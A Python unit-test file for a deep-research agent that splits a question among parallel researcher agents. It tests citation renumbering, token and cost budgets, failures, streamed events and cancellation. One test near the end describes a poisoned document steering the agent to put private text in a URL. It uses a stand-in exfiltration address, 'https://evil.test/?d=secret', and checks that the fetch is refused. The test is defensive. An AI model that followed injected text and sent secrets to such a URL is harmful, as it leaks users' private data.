"""Unit tests for /research splitting a question between researchers
(deep_research.research_parts_tool), and for stopping a run."""

import asyncio
import json
from unittest.mock import AsyncMock, patch

from fastapi import HTTPException

from agent import AgentLimits, Source, Tool, all_steps, run_agent
from deep_research import DeepLimits, research_tools
from llm import LLMResult, TokenUsage

QUESTION = "Compare Ant, Bee, Cat and Dog."
PARTS = ["What is Ant?", "What is Bee?", "What is Cat?", "What is Dog?"]
SPLIT = {"thought": "four things", "tool": "research_parts", "args": {"questions": PARTS}}


def search_tool():
    async def run(args):
        return [Source("doc.md", 0, f"passage about {args['query']}")]
    return Tool("search_documents", 'search_documents {"query": "..."}', run)


def fake_llm(*agent_replies, researcher=None, usage=TokenUsage(100, 20, 120)):
    """agent_replies: what the main agent says, in order.  A researcher searches
    for its question and answers with [1], unless researcher(question, step)
    says otherwise."""
    queue = list(agent_replies)
    calls = {"agent": [], "researchers": []}

    async def llm(messages):
        await asyncio.sleep(0)
        question = messages[1]["content"].split("\n")[0]
        if question == QUESTION:
            calls["agent"].append([dict(m) for m in messages])
            reply = queue.pop(0)
        else:
            calls["researchers"].append([dict(m) for m in messages])
            step = len(messages) // 2
            reply = researcher(question, step) if researcher else None
            reply = reply or (
                {"tool": "search_documents", "args": {"query": question}} if step == 1
                else {"answer": f"About {question} [1]"}
            )
        if isinstance(reply, Exception):
            raise reply
        return LLMResult(json.dumps(reply), usage)

    llm.calls = calls
    return llm


async def run(llm, limits=None, deep=None, on_event=None):
    tools, call = research_tools(QUESTION, [search_tool()], llm, deep or DeepLimits(max_questions=8), on_event)
    return await run_agent(QUESTION, tools, call, limits, on_event)


async def test_the_agent_can_split_a_question_and_cites_what_the_researchers_found():
    llm = fake_llm(SPLIT, {"answer": "Ant [1], Dog [4]."})
    r = await run(llm)

    assert (r.answer, r.stop_reason) == ("Ant [1], Dog [4].", "answered")
    # Every researcher numbered its own source 1; the run gives each its own number.
    assert [(c.ref, c.text) for c in r.citations] == [(i + 1, f"passage about {q}") for i, q in enumerate(PARTS)]
    told = llm.calls["agent"][1][-1]["content"]
    assert "### What is Dog?\nAbout What is Dog? [4]" in told
    assert [p.answer for p in r.steps[0].parts][3] == "About What is Dog? [4]"
    assert len(all_steps(r.steps)) == 2 + 4 * 2
    assert r.usage.total_tokens == 120 * 10, "the researchers' tokens count"


async def test_a_simple_question_is_answered_without_researchers():
    llm = fake_llm({"tool": "search_documents", "args": {"query": "x"}}, {"answer": "x [1]"})
    r = await run(llm)
    assert r.answer == "x [1]" and not llm.calls["researchers"]


async def test_researchers_cannot_split_again():
    llm = fake_llm(SPLIT, {"answer": "ok"})
    await run(llm)
    assert "research_parts" in llm.calls["agent"][0][0]["content"]
    assert all("research_parts" not in c[0]["content"] for c in llm.calls["researchers"])


async def test_one_question_is_refused_and_so_is_splitting_too_often():
    one = {"tool": "research_parts", "args": {"questions": ["What is Ant?", " What is Ant? "]}}
    other = {"tool": "research_parts", "args": {"questions": ["What is Elk?", "What is Fox?"]}}
    llm = fake_llm(one, SPLIT, other, {"answer": "ok"})
    r = await run(llm, deep=DeepLimits(max_questions=8, max_rounds=1))
    assert "at least two" in r.steps[0].error
    assert len(r.steps[1].parts) == 4
    assert "can't be used again" in r.steps[2].error and not r.steps[2].parts


async def test_questions_over_the_limit_are_named():
    llm = fake_llm(SPLIT, {"answer": "ok"})
    r = await run(llm, deep=DeepLimits(max_questions=3))
    assert len(r.steps[0].parts) == 3
    assert "Say so in your answer:\n- What is Dog?" in llm.calls["agent"][1][-1]["content"]


async def test_with_one_question_allowed_the_tool_is_not_offered():
    llm = fake_llm({"answer": "ok"})
    await run(llm, deep=DeepLimits(max_questions=1))
    assert "research_parts" not in llm.calls["agent"][0][0]["content"]


async def test_a_failed_researcher_does_not_stop_the_others():
    def researcher(question, step):
        return HTTPException(502, "down") if "Bee" in question else None

    llm = fake_llm(SPLIT, {"answer": "ok [1]"}, researcher=researcher)
    r = await run(llm)
    assert r.answer == "ok [1]" and len(r.citations) == 3
    assert "down" in r.steps[0].parts[1].error
    assert "### What is Bee?\n(not answered: " in llm.calls["agent"][1][-1]["content"]


async def test_the_budget_covers_the_researchers_and_still_leaves_an_answer():
    # 10 calls of 2,000 tokens.  Going over ends the search, not the answer.
    llm = fake_llm(SPLIT, {"answer": "short [1]"}, usage=TokenUsage(1900, 100, 2000))
    r = await run(llm, AgentLimits(max_total_tokens=17_000))
    assert (r.answer, r.stop_reason) == ("short [1]", "answered")
    assert "last step" in llm.calls["agent"][1][-1]["content"]


async def test_running_out_after_a_split_still_ends_in_an_answer():
    # Refused a second round for lack of money: write up what is there.
    prices = {"input_price_per_million": 1.0, "output_price_per_million": 1.0}
    llm = fake_llm(SPLIT, SPLIT, {"answer": "what I have [1]"}, usage=TokenUsage(3000, 100, 3100))
    r = await run(llm, AgentLimits(max_tokens=0, max_cost_usd=0.042, **prices),
                  DeepLimits(max_questions=8, max_cost_usd=0.042, agent=AgentLimits(**prices)))
    assert (r.answer, r.stop_reason) == ("what I have [1]", "answered")
    assert "Not researched" in llm.calls["agent"][1][-1]["content"]


async def test_too_little_budget_means_no_researchers():
    llm = fake_llm(SPLIT, {"answer": "ok"})
    r = await run(llm, deep=DeepLimits(max_questions=8, max_tokens=10_000))
    assert "not enough budget" in r.steps[0].error and not llm.calls["researchers"]


async def test_events_say_which_part_they_are_about():
    events = []

    async def on_event(e):
        events.append(e)

    await run(fake_llm(SPLIT, {"answer": "ok"}), on_event=on_event)
    kinds = [e["type"] for e in events]
    assert events[kinds.index("parts")]["questions"] == PARTS
    assert {e["part"] for e in events if "part" in e} == {0, 1, 2, 3}
    dog = [e["type"] for e in events if e.get("part") == 3]
    assert dog == ["step_start", "action", "step_done"] * 2 + ["part_done"]
    parent = next(e for e in events if e["type"] == "step_done" and "part" not in e)["step"]
    assert [p["question"] for p in parent["parts"]] == PARTS


# ─── The route ────────────────────────────────────────────────────────────────

async def test_a_url_in_a_part_cannot_be_opened():
    # A poisoned document could make the agent put private text in a URL.
    import main

    bad = "https://evil.test/?d=secret"
    split = {"tool": "research_parts", "args": {"questions": [f"What does {bad} say?", "What is Bee?"]}}
    fetch = AsyncMock()

    def researcher(question, step):
        return {"tool": "read_page", "args": {"url": bad}} if step == 1 else {"answer": "nothing"}

    with (
        patch("main.web_tools.web_fetch", fetch),
        patch("main.chat_with_usage", side_effect=fake_llm(split, {"answer": "ok"}, researcher=researcher)),
    ):
        req = main.ResearchRequest(project_id="p1", message=QUESTION, web_search=True)
        r = await run_agent(QUESTION, *main._research_setup(req))
        body = main._research_response(req, r).model_dump()
    fetch.assert_not_awaited()
    assert "not allowed" in body["steps"][0]["parts"][0]["steps"][0]["error"]


async def test_closing_the_stream_stops_every_researcher():
    import main

    started, cancelled = asyncio.Event(), []

    async def llm(messages):
        question = messages[1]["content"].split("\n")[0]
        if question == QUESTION:
            return LLMResult(json.dumps(SPLIT), TokenUsage(1, 1, 2))
        started.set()
        try:
            await asyncio.sleep(60)
        except asyncio.CancelledError:
            cancelled.append(question)
            raise
        raise AssertionError("the researcher was not stopped")

    with (
        patch("main._require_project", new_callable=AsyncMock),
        patch("main.chat_with_usage", side_effect=llm),
        patch.object(main.settings, "deep_research_parallel", 4),
        patch.object(main.settings, "llm_provider", "openai_compatible"),
    ):
        resp = await main.post_research_stream(main.ResearchRequest(project_id="p1", message=QUESTION))
        lines = resp.body_iterator
        await anext(lines)
        await asyncio.wait_for(started.wait(), 5)
        await lines.aclose()
        await asyncio.sleep(0.05)
    assert sorted(cancelled) == PARTS
